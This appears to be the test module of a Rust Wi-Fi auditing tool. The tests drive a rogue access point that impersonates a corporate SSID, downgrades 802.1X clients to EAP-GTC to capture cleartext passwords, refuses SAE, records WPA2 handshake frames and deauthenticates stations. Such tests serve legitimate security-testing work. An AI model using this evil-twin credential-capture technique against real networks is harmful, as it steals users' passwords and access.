    out.extend_from_slice(&beacon[2..4]); // duration
    out.extend_from_slice(&[0u8; 6]); // addr1: zeroed, client spliced per probe
    out.extend_from_slice(&beacon[10..BEACON_BODY]); // addr2/addr3/seq/tsf/interval/cap
    out.extend_from_slice(&elements);
    out
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::eap::eapol0::{extract_eap, wrap_eap};
    use crate::eap::inner::Capture;
    use crate::eap::packet::{EAP_TYPE_GTC, EAP_TYPE_IDENTITY, EapMessage, build_eap, parse_eap};
    use std::sync::atomic::{AtomicU64, Ordering};
    use std::sync::{Arc, Mutex};
    use wifit3_protocol::packet::{EapolPacketData, PacketBase};
    use wifit3_types::dot11::{AKM_802_1X, AKM_PSK};

    const BSSID: [u8; 6] = [0x02, 0xAA, 0xBB, 0xCC, 0xDD, 0xEE];
    const CLIENT: [u8; 6] = [0x02, 0x11, 0x22, 0x33, 0x44, 0x55];
    const SSID: &[u8] = b"CorpWiFi";

    /// A beacon-like frame long enough for the probe-response template.
    fn fake_beacon() -> Vec<u8> {
        let mut beacon = vec![0u8; BEACON_BODY];
        beacon[0] = 0x80;
        beacon[10..16].copy_from_slice(&BSSID);
        beacon[16..22].copy_from_slice(&BSSID);
        beacon
    }

    /// A fake clock in whole milliseconds the tests advance by hand (the baseline's
    /// injectable `clock`).
    fn fake_clock() -> (Arc<AtomicU64>, Box<dyn Fn() -> Duration + Send>) {
        let counter = Arc::new(AtomicU64::new(0));
        let shared = Arc::clone(&counter);
        (counter, Box::new(move || Duration::from_millis(shared.load(Ordering::SeqCst))))
    }

    fn options(
        strategy: &str,
        clock: Box<dyn Fn() -> Duration + Send>,
        on_capture: Option<CaptureCallback>,
        record_m1: Option<Box<dyn FnMut(Vec<u8>) + Send>>,
    ) -> EnterpriseOptions {
        EnterpriseOptions {
            strategy: strategy.to_string(),
            clock: Some(clock),
            on_capture,
            record_m1,
            ..Default::default()
        }
    }

    fn responder(strategy: &str, clock: Box<dyn Fn() -> Duration + Send>) -> EnterpriseResponder {
        EnterpriseResponder::new(
            BSSID,
            SSID.to_vec(),
            Channel::from(6u8),
            fake_beacon(),
            options(strategy, clock, None, None),
        )
        .expect("valid configuration")
    }

    fn base(type_id: u8, subtype: u8, to_ds: bool, raw: Vec<u8>) -> PacketBase {
        PacketBase {
            type_label: String::new(),
            type_id,
            subtype_id: subtype,
            bssid: mac_to_str(&BSSID),
            source: mac_to_str(&CLIENT),
            dest: mac_to_str(&BSSID),
            to_ds,
            from_ds: false,
            rssi: 0,
            raw,
            ssid: None,
            ssid_bytes: None,
        }
    }

    /// A 24-byte mgmt header + `body`, addressed to us from `client`.
    fn mgmt_packet(subtype: u8, body: Vec<u8>) -> Packet {
        let mut raw = vec![0u8; 24];
        raw[0] = subtype << 4;
        raw[1] = 0x01;
        raw[4..10].copy_from_slice(&BSSID);
        raw[10..16].copy_from_slice(&CLIENT);
        raw.extend_from_slice(&body);
        Packet { base: base(0, subtype, false, raw), body: PacketBody::Management }
    }

    /// An EAP data frame (client->AP) carrying `msg`, wrapped as EAPOL-EAP.
    fn eap_data_packet(msg: &EapMessage) -> Packet {
        let raw = build_eap(msg.code, msg.identifier, msg.eap_type, &msg.data).unwrap();
        let frame = wrap_eap(&raw, true, &BSSID, &CLIENT);
        Packet {
            base: base(2, 0x08, true, frame),
            body: PacketBody::Eap { eap_type: Some(msg.eap_type) },
        }
    }

    /// An EAPOL frame (client->AP) with protocol number `etype`.
    fn eapol_data_packet(etype: u8, msg_num: u8) -> Packet {
        let mut raw = vec![0u8; 24];
        raw[0] = 0x08;
        raw[1] = 0x03;
        raw[4..10].copy_from_slice(&BSSID);
        raw[10..16].copy_from_slice(&CLIENT);
        raw.extend_from_slice(&LLC_SNAP_EAPOL);
        raw.push(2); // EAPOL version
        raw.push(etype);
        raw.extend_from_slice(&0u16.to_be_bytes()); // body length
        Packet {
            base: base(2, 0x08, true, raw),
            body: PacketBody::Eapol(EapolPacketData { msg_num, ..Default::default() }),
        }
    }

    fn assoc_packet(akm: u8) -> Packet {
        let mut packet = mgmt_packet(0x00, vec![0u8; 6]);
        packet.body = PacketBody::AssocRequest { assoc_akm: Some(akm) };
        packet
    }

    /// The EAP message inside one of the responder's returned frames.
    fn eap_of(frame: &[u8]) -> EapMessage {
        let body = extract_eap(frame).expect("frame carries EAPOL-EAP");
        parse_eap(&body).expect("well-formed EAP")
    }

    #[test]
    fn unknown_strategy_is_rejected_at_construction() {
        let (_clock_fn, clock) = fake_clock();
        let err = match EnterpriseResponder::new(
            BSSID,
            SSID.to_vec(),
            Channel::from(6u8),
            fake_beacon(),
            options("nope", clock, None, None),
        ) {
            Ok(_) => panic!("an unknown strategy must be rejected at construction"),
            Err(e) => e,
        };
        assert!(err.contains("unknown strategy"));
    }

    #[test]
    fn probe_wildcard_direct_and_foreign_are_classified() {
        let (_counter, clock) = fake_clock();
        let mut responder = responder("cleartext", clock);
        // Wildcard: no SSID element.
        let mut packet = mgmt_packet(0x04, vec![]);
        packet.base.ssid_bytes = None;
        let frames = responder.on_rx(&packet);
        assert_eq!(responder.stats().probes_wildcard, 1);
        assert_eq!(frames.len(), 1);
        assert_eq!(frames[0][0] & 0xFC, 0x50); // probe response
        assert_eq!(&frames[0][4..10], &CLIENT); // client spliced into addr1
        // Direct: our SSID.
        let mut packet = mgmt_packet(0x04, vec![]);
        packet.base.ssid_bytes = Some(SSID.to_vec());
        responder.on_rx(&packet);
        assert_eq!(responder.stats().probes_direct, 1);
        // Foreign: ignored.
        let mut packet = mgmt_packet(0x04, vec![]);
        packet.base.ssid_bytes = Some(b"OtherNetwork".to_vec());
        assert!(responder.on_rx(&packet).is_empty());
        assert_eq!(responder.stats().probes_direct, 1);
    }

    #[test]
    fn open_auth_advances_and_sae_is_refused() {
        let (_counter, clock) = fake_clock();
        let mut responder = responder("cleartext", clock);
        let body = vec![0u8; 6]; // algorithm 0, sequence, status
        let frames = responder.on_rx(&mgmt_packet(0x0B, body));
        assert_eq!(responder.stats().auth, 1);
        assert_eq!(frames.len(), 1);
        let cs = mac_to_str(&CLIENT);
        assert_eq!(
            responder.stats().clients.get(&cs).unwrap().phase,
            EnterpriseClientPhase::Authed
        );
        // SAE (algorithm 3) is refused with status 13 (after algorithm + sequence).
        let mut sae = AUTH_ALG_SAE.to_le_bytes().to_vec();
        sae.extend_from_slice(&[0u8; 4]); // sequence + status
        let frames = responder.on_rx(&mgmt_packet(0x0B, sae));
        assert_eq!(frames.len(), 1);
        assert_eq!(
            u16::from_le_bytes([frames[0][28], frames[0][29]]),
            STATUS_NOT_SUPPORTED_AUTH_ALG
        );
    }

    #[test]
    fn eapol_start_begins_the_exchange_only_after_assoc() {
        let (_counter, clock) = fake_clock();
        let mut responder = responder("cleartext", clock);
        // A Start with no record: ignored.
        assert!(responder.on_rx(&eapol_data_packet(EAPOL_START, 0)).is_empty());
        // After an assoc the Start kicks off the exchange.
        let cs = mac_to_str(&CLIENT);
        responder.advance(&cs, EnterpriseClientPhase::Assoced, false);
        let frames = responder.on_rx(&eapol_data_packet(EAPOL_START, 0));
        assert_eq!(frames.len(), 1);
        assert_eq!(responder.stats().eap_started, 1);
        let msg = eap_of(&frames[0]);
        assert_eq!(msg.eap_type, EAP_TYPE_IDENTITY);
    }

    #[test]
    fn eapol_logoff_tears_down_and_deauths_without_reporting_identity_only() {
        let (_counter, clock) = fake_clock();
        let captured = Arc::new(Mutex::new(Vec::new()));
        let sink = Arc::clone(&captured);
        let mut responder = responder("cleartext", clock);
        responder.on_capture = Some(Box::new(move |cs, caps| {
            sink.lock().unwrap().push((cs, caps));
        }));
        let cs = mac_to_str(&CLIENT);
        responder.advance(&cs, EnterpriseClientPhase::Assoced, false);
        responder.on_rx(&eapol_data_packet(EAPOL_START, 0));
        // Logoff mid-exchange: identity-only captures are not reported, but the exchange
        // is torn down and the station deauthed with reason 3.
        let frames = responder.on_rx(&eapol_data_packet(EAPOL_LOGOFF, 0));
        assert_eq!(frames.len(), 1);
        assert_eq!(frames[0][24..26], DEAUTH_REASON_LEAVING.to_le_bytes());
        let rec = responder.stats().clients.get(&cs).unwrap();
        assert!(rec.deauthed);
        assert_eq!(rec.phase, EnterpriseClientPhase::Failed);
        assert_eq!(responder.stats().failed, 1);
        assert!(captured.lock().unwrap().is_empty());
    }

    #[test]
    fn stray_data_from_nonassociated_sta_is_deauthed() {
        let (_counter, clock) = fake_clock();
        let mut responder = responder("cleartext", clock);
        let mut raw = vec![0u8; 24];
        raw[0] = 0x08;
        raw[1] = 0x03;
        raw[4..10].copy_from_slice(&BSSID);
        raw[10..16].copy_from_slice(&CLIENT);
        let packet = Packet { base: base(2, 0x08, true, raw), body: PacketBody::Data };
        let frames = responder.on_rx(&packet);
        assert_eq!(frames.len(), 1);
        assert_eq!(frames[0][24..26], DEAUTH_REASON_STRAY.to_le_bytes());
        // An associated station's data is not stray.
        let cs = mac_to_str(&CLIENT);
        responder.advance(&cs, EnterpriseClientPhase::Assoced, false);
        assert!(responder.on_rx(&packet).is_empty());
    }

    #[test]
    fn watchdog_deauths_a_silent_station_after_the_idle_timeout() {
        let (counter, clock) = fake_clock();
        let mut responder = responder("cleartext", clock);
        let cs = mac_to_str(&CLIENT);
        responder.advance(&cs, EnterpriseClientPhase::Assoced, false);
        responder.on_rx(&eapol_data_packet(EAPOL_START, 0));
        // Just before the 15 s idle timeout: no deauth (the beacon still flows).
        counter.store(14_000, Ordering::SeqCst);
        assert!(responder.tick().iter().all(|f| f[0] & 0xFC != 0xC0));
        // Past it: a deauth (reason 1), the station failed.
        counter.store(16_000, Ordering::SeqCst);
        let frames = responder.tick();
        assert!(frames.iter().any(|f| {
            f.len() >= 26
                && f[0] & 0xFC == 0xC0
                && f[24..26] == DEAUTH_REASON_UNSPECIFIED.to_le_bytes()
        }));
        let rec = responder.stats().clients.get(&cs).unwrap();
        assert_eq!(rec.phase, EnterpriseClientPhase::Failed);
        assert!(rec.deauthed);
        assert_eq!(responder.stats().failed, 1);
    }

    #[test]
    fn n4_silent_peer_with_creds_gets_the_short_grace_and_is_reported() {
        let (counter, clock) = fake_clock();
        let captured = Arc::new(Mutex::new(Vec::new()));
        let sink = Arc::clone(&captured);
        let mut responder = responder("cleartext", clock);
        responder.on_capture = Some(Box::new(move |cs, caps| {
            sink.lock().unwrap().push((cs, caps));
        }));
        let cs = mac_to_str(&CLIENT);
        responder.advance(&cs, EnterpriseClientPhase::Assoced, false);
        responder.on_rx(&eapol_data_packet(EAPOL_START, 0));
        // A credential is in hand but the exchange never reached Success (the N4 case:
        // the peer rejects our random S= and stops answering).
        {
            let rec = responder.stats.clients.get_mut(&cs).unwrap();
            rec.captures.push(Capture::new(
                "gtc",
                Some("alice".to_string()),
                b"s3cr3t".to_vec(),
                Vec::new(),
            ));
            rec.phase = EnterpriseClientPhase::EapInner;
            rec.last_activity = Duration::ZERO;
        }
        // The full idle timeout would NOT apply: the grace window does.
        counter.store(3_000, Ordering::SeqCst);
        let frames = responder.tick();
        assert!(frames.iter().any(|f| {
            f.len() >= 26 && f[0] & 0xFC == 0xC0 && f[24..26] == DEAUTH_REASON_LEAVING.to_le_bytes()
        }));
        let rec = responder.stats.clients.get(&cs).unwrap();
        assert_eq!(rec.phase, EnterpriseClientPhase::Failed);
        assert_eq!(responder.stats().captured, 1);
        assert_eq!(captured.lock().unwrap().len(), 1);
    }

    #[test]
    fn retransmit_resends_bounded_and_cancels_on_response() {
        let (counter, clock) = fake_clock();
        let mut responder = responder("cleartext", clock);
        let cs = mac_to_str(&CLIENT);
        responder.advance(&cs, EnterpriseClientPhase::Assoced, false);
        let frames = responder.on_rx(&eapol_data_packet(EAPOL_START, 0));
        let identity = frames[0].clone();
        // Before the retransmit period: no resend (the beacon still flows).
        counter.store(500, Ordering::SeqCst);
        assert!(responder.tick().iter().all(|f| *f != identity));
        // At 1 s: the first resend; at 2 s and 3 s: two more; then it stops (max 3).
        let mut resends = 0;
        for second in 1..=4u64 {
            counter.store(second * 1000, Ordering::SeqCst);
            for frame in responder.tick() {
                if frame == identity {
                    resends += 1;
                }
            }
        }
        assert_eq!(resends, 3);
        // A station that answers cancels the retransmission.
        counter.store(0, Ordering::SeqCst);
        responder.advance(&cs, EnterpriseClientPhase::Assoced, false);
        let frames = responder.on_rx(&eapol_data_packet(EAPOL_START, 0));
        {
            let rec = responder.stats.clients.get_mut(&cs).unwrap();
            rec.frames_received += 1;
        }
        counter.store(1_000, Ordering::SeqCst);
        assert!(responder.tick().iter().all(|f| *f != frames[0]));
    }

    /// True for an EAPOL-Key frame: 24B MAC header + 8B LLC/SNAP, then version 2, type 3.
    fn is_eapol_key(frame: &[u8]) -> bool {
        frame.len() > 33 && frame[32] == 2 && frame[33] == 3
    }

    #[test]
    fn m1_resend_loop_sends_four_then_stops() {
        let (counter, clock) = fake_clock();
        let recorded = Arc::new(Mutex::new(Vec::new()));
        let sink = Arc::clone(&recorded);
        let mut responder = EnterpriseResponder::new(
            BSSID,
            SSID.to_vec(),
            Channel::from(6u8),
            fake_beacon(),
            options(
                "cleartext",
                clock,
                None,
                Some(Box::new(move |frame| {
                    sink.lock().unwrap().push(frame);
                })),
            ),
        )
        .unwrap();
        // A dual-mode PSK association gets the assoc response + M1, then three resends.
        let frames = responder.on_rx(&assoc_packet(AKM_PSK));
        assert_eq!(frames.len(), 2);
        assert!(is_eapol_key(&frames[1]));
        assert_eq!(recorded.lock().unwrap().len(), 1);
        // M1 #2 at +100 ms, #3 and #4 one second apart; nothing after the fourth.
        let mut m1_sends = 0;
        for offset in [100u64, 1_100, 2_100, 3_100, 5_000] {
            counter.store(offset, Ordering::SeqCst);
            for frame in responder.tick() {
                if is_eapol_key(&frame) {
                    m1_sends += 1;
                }
            }
        }
        assert_eq!(m1_sends, 3);
        assert_eq!(recorded.lock().unwrap().len(), 4);
    }

    #[test]
    fn m2_cancels_the_m1_loop() {
        let (counter, clock) = fake_clock();
        let mut responder = responder("cleartext", clock);
        responder.on_rx(&assoc_packet(AKM_PSK));
        // An M2 only means something on the WPA2 dual-mode path: it cancels the resends.
        responder.on_rx(&eapol_data_packet(EAPOL_KEY, 2));
        assert_eq!(responder.stats().m2, 1);
        let cs = mac_to_str(&CLIENT);
        assert!(!responder.stats.clients.get(&cs).is_none_or(|rec| rec.m1_pending));
        counter.store(10_000, Ordering::SeqCst);
        assert!(responder.tick().iter().all(|f| !is_eapol_key(f)));
    }

    #[test]
    fn sae_assoc_is_refused_with_invalid_pmkid() {
        let (_counter, clock) = fake_clock();
        let mut responder = responder("cleartext", clock);
        let frames = responder.on_rx(&assoc_packet(wifit3_types::dot11::AKM_SAE));
        assert_eq!(frames.len(), 1);
        // status 53 after capability(2).
        assert_eq!(u16::from_le_bytes([frames[0][26], frames[0][27]]), STATUS_INVALID_PMKID);
    }

    #[test]
    fn cleartext_gtc_capture_flows_end_to_end() {
        let (counter, clock) = fake_clock();
        let captured = Arc::new(Mutex::new(Vec::new()));
        let sink = Arc::clone(&captured);
        let mut responder = EnterpriseResponder::new(
            BSSID,
            SSID.to_vec(),
            Channel::from(6u8),
            fake_beacon(),
            options(
                "cleartext",
                clock,
                Some(Box::new(move |cs, caps| {
                    sink.lock().unwrap().push((cs, caps));
                })),
                None,
            ),
        )
        .unwrap();
        // Enterprise association: the 802.1X path answers with the assoc response and
        // the engine's first EAP-Request/Identity (trap (b): no M1).
        let frames = responder.on_rx(&assoc_packet(AKM_802_1X));
        assert_eq!(frames.len(), 2);
        let identity_request = eap_of(&frames[1]);
        assert_eq!(identity_request.eap_type, EAP_TYPE_IDENTITY);

        // Identity response -> the GTC offer.
        let identity_response = EapMessage {
            code: wifit3_protocol::eap::EAP_RESPONSE,
            identifier: identity_request.identifier,
            eap_type: EAP_TYPE_IDENTITY,
            data: b"alice".to_vec(),
        };
        let frames = responder.on_rx(&eap_data_packet(&identity_response));
        assert_eq!(frames.len(), 1);
        let gtc_offer = eap_of(&frames[0]);
        assert_eq!(gtc_offer.eap_type, EAP_TYPE_GTC);

        // GTC password -> EAP-Success and the capture report.
        let gtc_response = EapMessage {
            code: wifit3_protocol::eap::EAP_RESPONSE,
            identifier: gtc_offer.identifier,
            eap_type: EAP_TYPE_GTC,
            data: b"s3cr3t".to_vec(),
        };
        let frames = responder.on_rx(&eap_data_packet(&gtc_response));
        assert_eq!(frames.len(), 1);
        assert_eq!(eap_of(&frames[0]).code, wifit3_protocol::eap::EAP_SUCCESS);
        let cs = mac_to_str(&CLIENT);
        let rec = responder.stats().clients.get(&cs).unwrap();
        assert_eq!(rec.phase, EnterpriseClientPhase::Captured);
        assert_eq!(responder.stats().captured, 1);
        let reports = captured.lock().unwrap();
        assert_eq!(reports.len(), 1);
        let methods: Vec<&str> = reports[0].1.iter().map(|c| c.method.as_str()).collect();
        assert_eq!(methods, vec!["identity", "gtc"]);
        drop(reports);

        // The post-capture grace ends the exchange: deauth reason 3, all done.
        assert!(!responder.all_eap_done());
        counter.store(3_000, Ordering::SeqCst);
        let frames = responder.tick();
        assert!(frames.iter().any(|f| {
            f.len() >= 26 && f[0] & 0xFC == 0xC0 && f[24..26] == DEAUTH_REASON_LEAVING.to_le_bytes()
        }));
        assert!(responder.all_eap_done());
    }

    #[test]
    fn eapol_type_reads_the_protocol_number() {
        let mut raw = vec![0u8; 24];
        raw.extend_from_slice(&LLC_SNAP_EAPOL);
        raw.push(2); // version
        raw.push(EAPOL_KEY);
        assert_eq!(eapol_type(&raw), Some(EAPOL_KEY));
        assert_eq!(eapol_type(&[0u8; 24]), None);
    }

    #[test]
    fn probe_resp_template_drops_the_tim_and_keeps_the_rest() {
        let template = probe_resp_from(&fake_beacon());
        assert_eq!(&template[..2], &[0x50, 0x00]);
        assert_eq!(&template[4..10], &[0u8; 6]); // addr1 zeroed
        assert_eq!(template.len(), BEACON_BODY); // fixed header; the fake beacon carries no elements
        // A too-short beacon yields no template (the campaign never starts on one).
        assert!(probe_resp_from(&[0u8; 10]).is_empty());
    }

    #[test]
    fn all_eap_done_requires_every_station_out() {
        let (_counter, clock) = fake_clock();
        let mut responder = responder("cleartext", clock);
        assert!(!responder.all_eap_done());
        let cs = mac_to_str(&CLIENT);
        responder.advance(&cs, EnterpriseClientPhase::EapStart, false);
        let engine = EapEngine::new(&BSSID, &CLIENT, "cleartext", None).unwrap();
        responder.stats.clients.get_mut(&cs).unwrap().engine = Some(engine);
        assert!(!responder.all_eap_done());
        responder.stats.clients.get_mut(&cs).unwrap().deauthed = true;
        assert!(responder.all_eap_done());
    }
}
